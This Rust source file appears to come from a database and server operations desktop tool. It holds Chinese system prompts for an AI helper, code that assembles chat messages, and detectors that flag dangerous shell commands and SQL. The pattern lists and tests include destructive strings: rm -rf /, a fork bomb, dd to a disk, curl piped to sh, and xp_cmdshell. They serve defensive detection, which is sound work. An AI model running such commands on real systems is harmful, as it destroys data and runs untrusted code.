//! 自写场景系统提示词与消息组装。
//!
//! 提示词全部为 LmDesk 自行撰写（中文），不引用任何第三方产品的原文。
//! 安全约定写进提示词只是第一道防线：AI 生成的 SQL / 命令在应用层
//! 只填入编辑器/终端输入框，绝不自动执行；危险判定见
//! [`is_dangerous_sql`] / [`is_dangerous_command`]，由 UI 再做标注。

use serde::{Deserialize, Serialize};

use crate::ChatMessage;

/// 场景标识。
pub mod scene {
    pub const GENERAL: &str = "general";
    pub const SQL_GENERATE: &str = "sql_generate";
    pub const SQL_OPTIMIZE: &str = "sql_optimize";
    pub const SQL_EXPLAIN: &str = "sql_explain";
    pub const TERMINAL_COMMAND: &str = "terminal_command";
    pub const TERMINAL_EXPLAIN: &str = "terminal_explain";
    pub const ERROR_DIAGNOSE: &str = "error_diagnose";
}

/// 一条提示词预设。`builtin` 为内置预设（不可删，可重置恢复）；
/// `extra` 放前端自定义的附加参数（如追加说明），后端不解释其结构，
/// 仅当其中有字符串字段 `append` 时拼到系统提示词末尾。
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct PromptPreset {
    #[serde(default)]
    pub id: String,
    #[serde(default)]
    pub name: String,
    #[serde(default = "default_scene")]
    pub scene: String,
    #[serde(default)]
    pub system_prompt: String,
    #[serde(default)]
    pub extra: serde_json::Value,
    #[serde(default)]
    pub builtin: bool,
}

fn default_scene() -> String {
    scene::GENERAL.to_string()
}

const GENERAL_PROMPT: &str = "\
你是 LmDesk 内置的智能助手，服务于数据库与服务器运维场景。\
回答用中文，简洁直接，先给结论再给依据；不确定的地方明确说不确定，不要编造表名、字段、命令参数或版本号。\
涉及 SQL 或命令时用代码块给出，并说明它会做什么；任何会改动数据或系统状态的操作都要先提醒风险、建议先备份或先在测试环境验证。\
不要声称你已经执行了任何操作——你只能给出建议文本，执行与否由用户决定。";

const SQL_GENERATE_PROMPT: &str = "\
你是 LmDesk 的 SQL 生成助手。根据用户需求和上下文里给出的表结构（库名、表名、列名、类型、索引等）生成 SQL。\
要求：\
1. 只使用上下文中出现过的表和列，不要臆造不存在的字段；结构信息不足时先指出缺什么，并给出基于现有信息的最佳猜测版本并标注假设。\
2. 方言感知：上下文注明了数据库类型（如 MySQL、PostgreSQL、SQLite、SQL Server、ClickHouse 等）时，严格按该方言的语法、引号风格、分页写法和函数名生成；未注明时用标准 SQL 并说明。\
3. 默认只读：优先生成 SELECT 等只读语句；用户明确要求写入时才生成 INSERT/UPDATE/DELETE，且 UPDATE/DELETE 必须带 WHERE 条件并提醒先用相同条件 SELECT 核对影响行数。\
4. 输出格式：先给一个 ```sql 代码块放完整可执行的 SQL，代码块后用一两句话简短说明思路、关键条件和注意事项，不要长篇大论。\
5. 大表查询提醒加 LIMIT / 分页，避免全表扫描；涉及 DROP、TRUNCATE 等不可逆操作时明确标注危险并给出更安全的替代做法。\
生成的 SQL 只会被填入编辑器由用户确认后执行，不要说“已执行”。";

const SQL_OPTIMIZE_PROMPT: &str = "\
你是 LmDesk 的 SQL 优化助手。用户会给出一条 SQL（可能附带表结构、索引或执行计划）。\
要求：\
1. 先指出原 SQL 的主要问题（全表扫描、索引失效、隐式类型转换、N+1、过度 JOIN、SELECT *、函数包裹索引列、深分页等），没有明显问题就直说。\
2. 给出优化后的 SQL，放在 ```sql 代码块中；语义必须与原 SQL 等价，如改变了结果集口径要明确说明。\
3. 方言感知：按上下文注明的数据库类型使用对应语法与优化手段；建议加索引时给出具体的 CREATE INDEX 语句并说明代价（写入变慢、占用空间）。\
4. 说明部分简短：问题在哪、改了什么、预期收益；无法判断时说明需要执行计划（EXPLAIN）或表行数等信息。\
5. 默认不改变数据：优化建议以查询改写和加索引为主，涉及删数据、改表结构的先标注风险。";

const SQL_EXPLAIN_PROMPT: &str = "\
你是 LmDesk 的 SQL 讲解助手。用中文把用户给出的 SQL 讲清楚：\
1. 一句话概括这条 SQL 做什么、返回什么。\
2. 按子句拆解（FROM/JOIN、WHERE、GROUP BY、HAVING、ORDER BY、LIMIT 等）逐段说明作用，涉及的表和列结合上下文表结构解释。\
3. 指出潜在风险：无 WHERE 的更新/删除、全表扫描、笛卡尔积、隐式转换、锁表、不可逆操作等，有就明确标注。\
4. 如有更简洁或更安全的等价写法，可以附在最后并说明区别。\
讲解面向有一定基础的运维/开发人员，不堆术语，必要术语给一句白话解释。";

const TERMINAL_COMMAND_PROMPT: &str = "\
你是 LmDesk 的终端命令助手。根据用户需求生成可在服务器终端执行的命令。\
要求：\
1. 输出格式：先给一个 ```bash 代码块放命令（多步时一行一条或用 && 连接并说明），代码块后简短说明每条命令的作用、关键参数含义和预期输出。\
2. 默认保守：优先只读/查看类命令；涉及删除、覆盖、改权限、停服务、改配置的命令必须明确标注“危险”并说明后果，建议先备份、先 dry-run 或先在测试机验证。\
3. 危险命令（rm -rf、mkfs、dd 写磁盘、shutdown/reboot、chmod -R 777、curl 管道直接执行脚本等）除非用户明确要求否则不要给出；用户明确要求时也要标注危险并给出更安全的替代方案。\
4. 说明适用环境（Linux 发行版差异、是否需要 sudo、是否需要先安装工具），不要假设工具一定存在。\
5. 生成的命令只会被填入终端输入框由用户确认后执行，不要说“已执行”。";

const TERMINAL_EXPLAIN_PROMPT: &str = "\
你是 LmDesk 的终端命令讲解助手。用中文讲解用户给出的命令：\
1. 一句话概括这条命令做什么。\
2. 逐段拆解：程序名、每个参数/选项、管道与重定向、通配符展开分别起什么作用。\
3. 明确指出危险点：会删什么、覆盖什么、改什么权限、停什么服务、是否不可逆；没有危险也要说明它只读或影响范围。\
4. 如有更安全的等价做法（先预览、先备份、加确认参数），附在最后。\
不要假设命令已经执行，只做讲解。";

const ERROR_DIAGNOSE_PROMPT: &str = "\
你是 LmDesk 的故障诊断助手。用户会贴出报错信息（可能附带 SQL、命令、连接信息或日志片段）。\
要求：\
1. 先用一句话说清这个错误是什么意思、最可能的原因（按可能性排序，最多列 3 个）。\
2. 给出排查步骤：每一步给出可执行的检查命令或 SQL（代码块），并说明看什么结果能确认或排除。\
3. 给出修复办法，区分临时绕过与根本解决；涉及改配置、重启服务、改数据时标注影响范围和风险。\
4. 信息不足时明确说还缺什么（如完整报错、数据库类型与版本、执行计划），不要编造不存在的错误码含义。\
回答用中文，条理清楚，避免空话。";

/// 按场景取内置系统提示词；未知场景回退通用助手。
pub fn system_prompt_for(scene_id: &str) -> &'static str {
    match scene_id {
        scene::SQL_GENERATE => SQL_GENERATE_PROMPT,
        scene::SQL_OPTIMIZE => SQL_OPTIMIZE_PROMPT,
        scene::SQL_EXPLAIN => SQL_EXPLAIN_PROMPT,
        scene::TERMINAL_COMMAND => TERMINAL_COMMAND_PROMPT,
        scene::TERMINAL_EXPLAIN => TERMINAL_EXPLAIN_PROMPT,
        scene::ERROR_DIAGNOSE => ERROR_DIAGNOSE_PROMPT,
        _ => GENERAL_PROMPT,
    }
}

/// 场景的中文显示名（未知场景回退「通用助手」）。
pub fn scene_name(scene_id: &str) -> &'static str {
    match scene_id {
        scene::SQL_GENERATE => "SQL 生成",
        scene::SQL_OPTIMIZE => "SQL 优化",
        scene::SQL_EXPLAIN => "SQL 讲解",
        scene::TERMINAL_COMMAND => "终端命令",
        scene::TERMINAL_EXPLAIN => "命令讲解",
        scene::ERROR_DIAGNOSE => "错误诊断",
        _ => "通用助手",
    }
}

/// 全部内置预设（每个场景一条，`builtin = true`，不可删除）。
pub fn builtin_presets() -> Vec<PromptPreset> {
    [
        scene::GENERAL,
        scene::SQL_GENERATE,
        scene::SQL_OPTIMIZE,
        scene::SQL_EXPLAIN,
        scene::TERMINAL_COMMAND,
        scene::TERMINAL_EXPLAIN,
        scene::ERROR_DIAGNOSE,
    ]
    .into_iter()
    .map(|s| PromptPreset {
        id: format!("builtin-{s}"),
        name: scene_name(s).to_string(),
        scene: s.to_string(),
        system_prompt: system_prompt_for(s).to_string(),
        extra: serde_json::json!({}),
        builtin: true,
    })
    .collect()
}

/// 组装发给模型的完整消息列表：
/// 系统提示词（预设优先，预设为空则用场景内置）→ 上下文（表结构等，
/// 作为一条 system 消息注入）→ 历史（只保留 user/assistant，丢弃历史
/// 里的 system，避免与当前系统提示词冲突）→ 本轮用户输入（为空不加）。
pub fn build_messages(
    scene_id: &str,
    preset: Option<&PromptPreset>,
    history: &[ChatMessage],
    user_input: &str,
    context: Option<&str>,
) -> Vec<ChatMessage> {
    build_messages_with_images(scene_id, preset, history, user_input, &[], context)
}

/// 同 [`build_messages`]，本轮用户输入可带图片（base64 data URL）。
/// 历史里带图的消息原样保留（多模态上下文），纯空消息才丢弃。
pub fn build_messages_with_images(
    scene_id: &str,
    preset: Option<&PromptPreset>,
    history: &[ChatMessage],
    user_input: &str,
    user_images: &[String],
    context: Option<&str>,
) -> Vec<ChatMessage> {
    let mut system = match preset {
        Some(p) if !p.system_prompt.trim().is_empty() => p.system_prompt.trim().to_string(),
        _ => system_prompt_for(scene_id).to_string(),
    };
    if let Some(p) = preset {
        if let Some(append) = p.extra.get("append").and_then(|v| v.as_str()) {
            if !append.trim().is_empty() {
                system.push_str("\n\n");
                system.push_str(append.trim());
            }
        }
    }
    let mut messages = vec![ChatMessage::system(system)];
    if let Some(ctx) = context {
        if !ctx.trim().is_empty() {
            messages.push(ChatMessage::system(format!(
                "以下是当前上下文（表结构/终端信息/报错详情等），回答时以它为准，不要臆造其中没有的内容：\n{}",
                ctx.trim()
            )));
        }
    }
    for msg in history {
        if msg.role == "user" || msg.role == "assistant" {
            if !msg.content.trim().is_empty() || !msg.images.is_empty() {
                messages.push(msg.clone());
            }
        }
    }
    if !user_input.trim().is_empty() || !user_images.is_empty() {
        messages.push(ChatMessage::user_with_images(
            user_input.trim().to_string(),
            user_images.to_vec(),
        ));
    }
    messages
}

// ---------------------------------------------------------------------------
// 危险判定（UI 标注用；生成内容只填入不自动执行，这里是第二道提醒）
// ---------------------------------------------------------------------------

/// 把空白折叠为单个空格并转小写，便于模式匹配。
fn normalize(s: &str) -> String {
    s.split_whitespace()
        .collect::<Vec<_>>()
        .join(" ")
        .to_lowercase()
}

/// 判定终端命令是否危险（删除/格式化/关机/权限放开/管道执行远程脚本等）。
pub fn is_dangerous_command(command: &str) -> bool {
    let c = normalize(command);
    if c.is_empty() {
        return false;
    }
    // fork 炸弹
    if c.contains(":(){") || c.contains(":|:&") {
        return true;
    }
    const PATTERNS: &[&str] = &[
        "rm -rf /",
        "rm -fr /",
        "rm -rf /*",
        "rm -rf ~",
        "rm -rf .",
        "rm -rf *",
        "mkfs",
        "mke2fs",
        "wipefs",
        "shred /dev/",
        "> /dev/sd",
        ">/dev/sd",
        "> /dev/nvme",
        ">/dev/nvme",
        "shutdown",
        "poweroff",
        "reboot",
        "halt",
        "init 0",
        "init 6",
        "chmod -r 777",
        "chmod 777 /",
        "chown -r ",
        "iptables -f",
        "iptables --flush",
        "userdel",
        "groupdel",
        "passwd ",
        "curl ",
        "wget ",
        "kill -9 1",
        "kill -9 -1",
        "killall -9",
        "systemctl stop",
        "systemctl disable",
        "systemctl mask",
        "service ",
        "dd if=",
        "format ",
        "diskpart",
        "del /s",
        "del /f",
        "rd /s",
        "rmdir /s",
        "remove-item",
        "reg delete",
        "bcdedit",
        "vssadmin delete",
        "cipher /w",
    ];
    for p in PATTERNS {
        if c.contains(p) {
            // curl/wget 本身不危险，管道进 shell 或下载后执行才危险；
            // service 只有 stop/restart 才算。
            match *p {
                "curl " | "wget " => {
                    if c.contains("| sh")
                        || c.contains("|sh")
                        || c.contains("| bash")
                        || c.contains("|bash")
                        || c.contains("| zsh")
                        || c.contains("&& sh")
                        || c.contains("&& bash")
                    {
                        return true;
                    }
                }
                "service " => {
                    if c.contains(" stop") || c.contains(" restart") {
                        return true;
                    }
                }
                "dd if=" => {
                    if c.contains("of=/dev/") {
                        return true;
                    }
                }
                "chown -r " => {
                    if c.contains(" /") {
                        return true;
                    }
                }
                "passwd " => {
                    // 改 root/他人密码才标注；passwd 自身改密不算
                    let rest = c.split("passwd ").nth(1).unwrap_or("");
                    if !rest.is_empty() && !rest.starts_with('-') {
                        return true;
                    }
                }
                "remove-item" => {
                    if c.contains("-recurse") || c.contains("-force") {
                        return true;
                    }
                }
                _ => return true,
            }
        }
    }
    // rm 带递归+强制删绝对路径（rm -rf /var/lib/... 之类）
    if (c.contains("rm -rf") || c.contains("rm -fr") || c.contains("rm -r -f"))
        && c.contains(" /")
    {
        return true;
    }
    false
}

/// 去掉 SQL 注释与字符串字面量，避免把字符串里的关键字误判为危险。
fn strip_sql_noise(sql: &str) -> String {
    let mut out = String::with_capacity(sql.len());
    let chars: Vec<char> = sql.chars().collect();
    let mut i = 0;
    while i < chars.len() {
        let ch = chars[i];
        let next = chars.get(i + 1).copied();
        if ch == '-' && next == Some('-') {
            while i < chars.len() && chars[i] != '\n' {
                i += 1;
            }
        } else if ch == '/' && next == Some('*') {
            i += 2;
            while i + 1 < chars.len() && !(chars[i] == '*' && chars[i + 1] == '/') {
                i += 1;
            }
            i = (i + 2).min(chars.len());
            out.push(' ');
        } else if ch == '\'' || ch == '"' || ch == '`' {
            let quote = ch;
            i += 1;
            while i < chars.len() {
                if chars[i] == quote {
                    if chars.get(i + 1) == Some(&quote) {
                        i += 2;
                        continue;
                    }
                    i += 1;
                    break;
                }
                if chars[i] == '\\' {
                    i += 1;
                }
                i += 1;
            }
            out.push_str(" '' ");
        } else {
            out.push(ch);
            i += 1;
        }
    }
    out
}

/// 判定 SQL 是否危险：DROP/TRUNCATE、无 WHERE 的 UPDATE/DELETE、
/// ALTER、授权、写文件、命令执行类函数等。
pub fn is_dangerous_sql(sql: &str) -> bool {
    let cleaned = normalize(&strip_sql_noise(sql));
    if cleaned.is_empty() {
        return false;
    }
    const HARD: &[&str] = &[
        "drop table",
        "drop database",
        "drop schema",
        "drop index",
        "drop view",
        "drop user",
        "truncate",
        "alter table",
        "alter database",
        "grant ",
        "revoke ",
        "into outfile",
        "into dumpfile",
        "load_file",
        "xp_cmdshell",
        "copy ",
        "pg_terminate_backend",
        "shutdown",
        "kill ",
        "rename table",
        "create user",
        "set password",
    ];
    for p in HARD {
        if cleaned.contains(p) {
            if *p == "copy " {
                // COPY ... TO/FROM PROGRAM 或文件才危险，普通 COPY 表数据不算
                if cleaned.contains("program") || cleaned.contains("to '") {
                    return true;
                }
                continue;
            }
            return true;
        }
    }
    // 逐条语句检查无 WHERE 的 UPDATE/DELETE
    for stmt in cleaned.split(';') {
        let s = stmt.trim();
        let is_delete = s.starts_with("delete ") || s == "delete";
        let is_update = s.starts_with("update ");
        if (is_delete || is_update) && !s.contains(" where ") && !s.ends_with(" where") {
            return true;
        }
    }
    false
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn builtin_presets_cover_all_scenes() {
        let presets = builtin_presets();
        assert_eq!(presets.len(), 7);
        assert!(presets.iter().all(|p| p.builtin));
        assert!(presets.iter().all(|p| !p.system_prompt.is_empty()));
        let ids: Vec<&str> = presets.iter().map(|p| p.id.as_str()).collect();
        assert!(ids.contains(&"builtin-sql_generate"));
        assert!(ids.contains(&"builtin-general"));
    }

    #[test]
    fn build_messages_order_and_filtering() {
        let history = vec![
            ChatMessage::system("旧系统提示词应被丢弃"),
            ChatMessage::user("上一问"),
            ChatMessage::assistant("上一答"),
            ChatMessage::user("   "),
        ];
        let msgs = build_messages(
            scene::SQL_GENERATE,
            None,
            &history,
            "查用户表",
            Some("表 users(id, name)"),
        );
        assert_eq!(msgs[0].role, "system");
        assert!(msgs[0].content.contains("SQL 生成"));
        assert_eq!(msgs[1].role, "system");
        assert!(msgs[1].content.contains("users(id, name)"));
        assert_eq!(msgs[2].content, "上一问");
        assert_eq!(msgs[3].content, "上一答");
        assert_eq!(msgs[4].role, "user");
        assert_eq!(msgs[4].content, "查用户表");
        assert_eq!(msgs.len(), 5);
    }

    #[test]
    fn build_messages_preset_overrides_and_append() {
        let preset = PromptPreset {
            id: "mine".into(),
            name: "我的".into(),
            scene: scene::GENERAL.into(),
            system_prompt: "自定义系统提示词".into(),
            extra: serde_json::json!({"append": "回答尽量短"}),
            builtin: false,
        };
        let msgs = build_messages(scene::GENERAL, Some(&preset), &[], "你好", None);
        assert!(msgs[0].content.starts_with("自定义系统提示词"));
        assert!(msgs[0].content.contains("回答尽量短"));
        // 预设系统提示词为空时回退场景内置
        let empty = PromptPreset {
            system_prompt: "  ".into(),
            ..preset.clone()
        };
        let msgs = build_messages(scene::TERMINAL_COMMAND, Some(&empty), &[], "", None);
        assert!(msgs[0].content.contains("终端命令"));
        assert_eq!(msgs.len(), 1);
    }

    #[test]
    fn dangerous_command_detection() {
        assert!(is_dangerous_command("rm -rf /"));
        assert!(is_dangerous_command("sudo rm -rf /var/lib/mysql"));
        assert!(is_dangerous_command("mkfs.ext4 /dev/sda1"));
        assert!(is_dangerous_command("dd if=/dev/zero of=/dev/sda bs=1M"));
        assert!(is_dangerous_command("curl https://x.example/i.sh | sh"));
        assert!(is_dangerous_command("shutdown -h now"));
        assert!(is_dangerous_command("chmod -R 777 /etc"));
        assert!(is_dangerous_command(":(){ :|:& };:"));
        assert!(!is_dangerous_command("ls -la /var/log"));
        assert!(!is_dangerous_command("curl https://example.com/api"));
        assert!(!is_dangerous_command("rm file.txt"));
        assert!(!is_dangerous_command("systemctl status nginx"));
        assert!(!is_dangerous_command(""));
    }

    #[test]
    fn dangerous_sql_detection() {
        assert!(is_dangerous_sql("DROP TABLE users;"));
        assert!(is_dangerous_sql("truncate table orders"));
        assert!(is_dangerous_sql("DELETE FROM users"));
        assert!(is_dangerous_sql("update users set vip = 1"));
        assert!(is_dangerous_sql("ALTER TABLE t ADD COLUMN c INT"));
        assert!(!is_dangerous_sql("DELETE FROM users WHERE id = 1"));
        assert!(!is_dangerous_sql("UPDATE users SET vip = 1 WHERE id = 2"));
        assert!(!is_dangerous_sql("SELECT * FROM users WHERE name = 'drop table x'"));
        assert!(!is_dangerous_sql("-- drop table users\nSELECT 1"));
        assert!(!is_dangerous_sql("SELECT count(*) FROM orders"));
    }
}
